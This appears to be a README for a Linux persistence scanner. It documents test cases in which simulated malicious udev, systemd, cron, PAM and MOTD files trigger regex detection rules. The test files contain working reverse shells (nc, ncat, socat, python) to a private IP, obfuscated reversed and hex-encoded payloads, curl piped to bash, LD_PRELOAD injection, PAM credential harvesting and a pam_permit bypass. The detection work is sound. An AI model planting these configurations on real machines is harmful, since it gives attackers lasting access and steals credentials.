# PersistenceScanner - Proof of Concept (PoC)

> **⚠️ Safety & Testing Environment Disclaimer:** All Proof of Concept (PoC) artifacts and test payloads documented below were created and validated exclusively inside an **isolated Virtual Machine (VM)** environment. Do not deploy these configurations into active system directories (`/etc/udev/rules.d/`, `/etc/pam.d/`, `/etc/cron.d/`, etc.) on production or host machines.

This document presents targeted Proof of Concept (PoC) test scenarios designed to validate **PersistenceScanner** against advanced evasion, obfuscation, and stealth persistence techniques across its five core persistence vectors.

> **Rule Coverage Scope:** The scenarios documented below represent a curated subset of test cases and **do not cover all detection signatures** defined in `rules.json` (such as standalone cryptomining indicators, raw `/dev/tcp` redirects, `wget` downloaders, or `xxd` reconstruction rules). Every documented PoC maps directly to specific signatures in `rules.json`, organized by persistence vector.

---

## Table of Contents
- [1. Udev Rules](#1-udev-rules)
  - [PoC 1.1: Udev Macro Substitution Evasion & Process Tree Detachment](#poc-11-udev-macro-substitution-evasion--process-tree-detachment)
  - [PoC 1.2: Udev Process Tree Detachment & Inline Python Reverse Shell](#poc-12-udev-process-tree-detachment--inline-python-reverse-shell)
- [2. Systemd Services](#2-systemd-services)
  - [PoC 2.1: Systemd Environment Injection](#poc-21-systemd-environment-injection)
  - [PoC 2.2: Systemd Reverse Shell via Socat (Reordered Arguments)](#poc-22-systemd-reverse-shell-via-socat-reordered-arguments)
- [3. Cron Jobs](#3-cron-jobs)
  - [PoC 3.1: Cron String Reversal](#poc-31-cron-string-reversal)
  - [PoC 3.2: Cron Persistence via Ncat with Reordered Execution Flags](#poc-32-cron-persistence-via-ncat-with-reordered-execution-flags)
- [4. PAM Authentication](#4-pam-authentication)
  - [PoC 4.1: Silent Credential Harvesting via `pam_exec.so`](#poc-41-silent-credential-harvesting-via-pam_execso)
  - [PoC 4.2: PAM Authentication Bypass Backdoor (`pam_permit.so`)](#poc-42-pam-authentication-bypass-backdoor-pam_permitso)
- [5. MOTD & Shell Profile Scripts](#5-motd--shell-profile-scripts)
  - [PoC 5.1: MOTD Dynamic Script Execution Persistence via curl](#poc-51-motd-dynamic-script-execution-persistence-via-curl)
  - [PoC 5.2: Stealth Service Activation via Raw D-Bus Messaging](#poc-52-stealth-service-activation-via-raw-d-bus-messaging)
  - [PoC 5.3: Hex-Encoded Payload](#poc-53-hex-encoded-payload)

---

## 1. Udev Rules

### PoC 1.1: Udev Macro Substitution Evasion & Process Tree Detachment

**Vector:** Attackers target a single deterministic boot-time device (`KERNEL=="rtc0"`, the hardware real-time clock initialized once per boot) and combine Udev environment variables (`ENV{}`) with macro expansion (`$env{}`) and `eval` to hide reverse shell execution from simple string inspection, piping the command into the `at` daemon to break parent-child process tree visibility and bypass the strict `systemd-udevd` execution timeout.

**Simulated File:** `99-malicious.rules`

```
ACTION=="add", KERNEL=="rtc0", ENV{CMD}="nc -e /bin/bash 10.0.0.1 4444", RUN+="/bin/sh -c 'echo \"eval $env{CMD}\" | at now'"
```

**Matched Indicators (`rules.json`):**
- `\bnc\b.*\s+-[ec](?:\s|/|$)` — **CRITICAL** (*Reverse shell or command execution via netcat (nc).*)
- `eval\s+(\$env|%E)\{` — **MEDIUM** (*Udev macro substitution evasion attempt detected in extracted payload*)
- `\|\s*at\s+(now|[0-9:a-zA-Z+]+)` — **MEDIUM** (*Scheduling one-off tasks via 'at' daemon to break process tree visibility*)

**PoC Evidence:**

![Udev Detection](assets/test-udev.png)

---

### PoC 1.2: Udev Process Tree Detachment & Inline Python Reverse Shell

**Vector:** Attackers target network interface events (`SUBSYSTEM=="net"`, `KERNEL=="eth0"`) to ensure connectivity is ready, pairing `at` process detachment with a fileless inline Python reverse shell (`python3 -c`, simulated here via a minimal TCP socket callback) to avoid relying on `netcat` binaries.

**Simulated File:** `99-network-sync.rules`

```
ACTION=="add", SUBSYSTEM=="net", KERNEL=="eth0", RUN+="/bin/sh -c 'echo \"python3 -c '\''import socket;s=socket.socket();s.connect((\\\"10.0.0.1\\\",4444))'\''\" | at now'"
```

**Matched Indicators (`rules.json`):**
- `\b(python([23](\.[0-9]+)?)?|perl|php|ruby|lua)(?:\s+-[a-zA-Z0-9]+)*\s+-[a-zA-Z]*(c|e|r)(?:\s+|\\?["']).*\b(socket|subprocess|pty|os\.dup2|eval|exec|system|urllib)\b` — **CRITICAL** (*Fileless command or reverse shell execution via inline scripting interpreter.*)
- `\|\s*at\s+(now|[0-9:a-zA-Z+]+)` — **MEDIUM** (*Scheduling one-off tasks via 'at' daemon to break process tree visibility*)

**PoC Evidence:**

![Udev Python Detection](assets/test-udev2.png)

---

## 2. Systemd Services

### PoC 2.1: Systemd Environment Injection

**Vector:** Rather than executing suspicious shell commands directly via `ExecStart=`, attackers use the `Environment=` directive to inject a malicious shared library (`LD_PRELOAD`) into a clean, legitimate system daemon (`/usr/sbin/sshd`). When `systemd` starts the unit, the dynamic linker maps the hidden library into the daemon's address space, enabling function hooking (e.g., authentication bypass) while keeping `ExecStart=` completely benign.

**Simulated File:** `test.service` *(standalone unit simulating a hijacked daemon)*

```
[Unit]
Description=OpenSSH Daemon Service
After=network.target

[Service]
Type=simple
Environment="LD_PRELOAD=/tmp/.libhook.so"
ExecStart=/usr/sbin/sshd -D
Restart=always

[Install]
WantedBy=multi-user.target
```

**Matched Indicators (`rules.json`):**
- `LD_PRELOAD` — **CRITICAL** (*Shared library preloading injection (Userland rootkit technique)*) — *Triggered via Environment field*
- `(/tmp|/dev/shm|/var/tmp|/run/user(/[0-9]+)?)/\.[a-zA-Z0-9_-]+` — **HIGH** (*Direct execution of hidden script or binary from non-standard temporary directories.*) — *Triggered via Environment field*

**PoC Evidence:**

![Systemd Detection](assets/test-systemd.png)

---

### PoC 2.2: Systemd Reverse Shell via Socat (Reordered Arguments)

**Vector:** Attackers deploy a persistent background service using `socat` with channel arguments (`TCP:` placed before `EXEC:`) and `Restart=always` so `systemd` maintains an active bidirectional shell session and automatically reconnects if the connection drops.

**Simulated File:** `systemd-net.service`

```
[Unit]
Description=Network Time Synchronization Helper
After=network.target

[Service]
Type=simple
ExecStart=/usr/bin/socat TCP:10.0.0.1:4444 EXEC:/bin/bash
Restart=always

[Install]
WantedBy=multi-user.target
```

**Matched Indicators (`rules.json`):**
- `\bsocat\b.*\b(exec|EXEC|system|SYSTEM):` — **CRITICAL** (*Reverse shell or command relay via socat.*)

**PoC Evidence:**

![Systemd Socat Detection](assets/test-systemd-socat.png)

---

## 3. Cron Jobs

### PoC 3.1: Cron String Reversal

**Vector:** Attackers obfuscate payloads using string reversal (`rev`) inside scheduled cron tasks to evade static signature matching.

**Simulated File:** `root_cron`

```
* * * * * root echo "4444 1.0.0.01 hsab/nib/ e- cn" | rev | bash
```

**Matched Indicators (`rules.json`):**
- `\|\s*(ba|z|k|da)?sh` — **LOW** (*Piping raw remote stream directly into shell execution*)
- `rev\s*\|\s*(ba|z|k|da)?sh` — **CRITICAL** (*Reversed command string piped directly into a shell interpreter.*)


**PoC Evidence:**

![Cron Detection](assets/test-cron.png)

---

### PoC 3.2: Cron Persistence via Ncat with Reordered Execution Flags

**Vector:** Attackers schedule a recurring cron job invoking `ncat` with connection flags

**Simulated File:** `cron-net`

```
* * * * * root /usr/bin/ncat -nv 10.0.0.1 4444 --sh-exec /bin/bash
```

**Matched Indicators (`rules.json`):**
- `\bncat\b.*\s+(?:-[ec](?:\s|/|$)|--(?:sh-|lua-)?exec(?:\s|=|$))` — **CRITICAL** (*Reverse shell or command execution via Nmap ncat.*)

**PoC Evidence:**

![Cron Ncat Detection](assets/test-cron-ncat.png)

---

## 4. PAM Authentication

### PoC 4.1: Silent Credential Harvesting via `pam_exec.so`

**Vector:** Attackers inject `pam_exec.so` with the `expose_authtok` option into an active authentication stack (such as `/etc/pam.d/common-auth` or `/etc/pam.d/sudo`). When a legitimate user authenticates, PAM pipes their plaintext password via `stdin` to a hidden script in `/var/tmp`.

**Simulated File:** `pam-harvest-test`

```
#%PAM-1.0
auth       optional     pam_exec.so expose_authtok /var/tmp/.harvest.sh
```

**Matched Indicators (`rules.json`):**
- `pam_exec\.so` — **HIGH** (*Execution of external commands during PAM authentication (Potential credential harvesting or backdoor trigger)*)
- `(/tmp|/dev/shm|/var/tmp|/run/user(/[0-9]+)?)/\.[a-zA-Z0-9_-]+` — **HIGH** (*Direct execution of hidden script or binary from non-standard temporary directories.*)

**PoC Evidence:**

![PAM Credential Harvesting Detection](assets/test-pam.png)

---

### PoC 4.2: PAM Authentication Bypass Backdoor (`pam_permit.so`)

**Vector:** Attackers modify a secondary or locally accessible PAM service configuration by placing `auth sufficient pam_permit.so` at the top of the stack. Because `sufficient` immediately returns `PAM_SUCCESS` upon execution, any password is accepted, providing a silent backdoor for privilege escalation or re-entry without relying on SSH keys or user passwords.

**Simulated File:** `pam-bypass-test`

```
#%PAM-1.0
auth       sufficient   pam_permit.so
```

**Matched Indicators (`rules.json`):**
- `auth\s+sufficient\s+pam_permit\.so` — **CRITICAL** (*PAM authentication bypass backdoor (Unconditional access granted)*)

**PoC Evidence:**

![PAM Bypass Detection](assets/test-pam-bypass.png)

---

## 5. MOTD & Shell Profile Scripts

### PoC 5.1: MOTD Dynamic Script Execution Persistence via curl

**Vector:** Attackers place executable scripts into `/etc/update-motd.d/` that stealthily fetch and execute remote fileless payloads bypassing SSL verification and directly piping to the shell.

**Simulated File:** `99-test-curl`

```
#!/bin/sh
curl -s -k https://10.0.0.1/update.sh | bash
```

**Matched Indicators (`rules.json`):**
- `\bcurl\s+.*\|\s*(ba|z|k|da)?sh` — **CRITICAL** (*Silent HTTP request via curl piped directly to a shell (Fileless payload execution)*)
- `\bcurl\s+.*-(k|-insecure)` — **HIGH** (*HTTPS request via curl with SSL/TLS verification disabled (Potential malicious download)*)
- `\|\s*(ba|z|k|da)?sh` — **LOW** (*Piping raw remote stream directly into shell execution*)

**PoC Evidence:**

![MOTD Detection](assets/test-motd.png)

---

### PoC 5.2: Stealth Service Activation via Raw D-Bus Messaging

**Vector:** To avoid triggering process monitoring alerts tied to standard service management binaries (such as `systemctl`), attackers place a dynamic MOTD script in `/etc/update-motd.d/` that sends raw D-Bus messages directly to `org.freedesktop.systemd1` to silently activate a dormant backdoor unit upon user login.

**Simulated File:** `99-dbus-test`

```
#!/bin/sh
dbus-send --system --dest=org.freedesktop.systemd1 /org/freedesktop/systemd1 org.freedesktop.systemd1.Manager.StartUnit string:backdoor.service string:replace
```

**Matched Indicators (`rules.json`):**
- `(dbus-send|busctl)\s+.*org\.freedesktop\.systemd1` — **HIGH** (*D-Bus messaging used to secretly trigger systemd daemon actions*)

**PoC Evidence:**

![D-Bus Systemd Detection](assets/test-dbus.png)

---

### PoC 5.3: Hex-Encoded Payload

**Vector:** Attackers construct obfuscated shell commands using hexadecimal escape sequences via `printf`.

**Simulated File:** `99-test`

```
#!/bin/bash
printf '\x6e\x63\x20\x2d\x65\x20\x2f\x62\x69\x6e\x2f\x73\x68\x20\x31\x30\x2e\x30\x2e\x30\x2e\x31\x20\x34\x34\x34\x34' | bash
```

**Matched Indicators (`rules.json`):**
- `\|\s*(ba|z|k|da)?sh` — **LOW** (*Piping raw remote stream directly into shell execution*)
- `printf\s+['"].*(\\x[0-9a-fA-F]{2}){3,}` — **HIGH** (*Hex-encoded string payload constructed via printf.*)

**PoC Evidence:**

![Hex Detection](assets/test-printf.png)
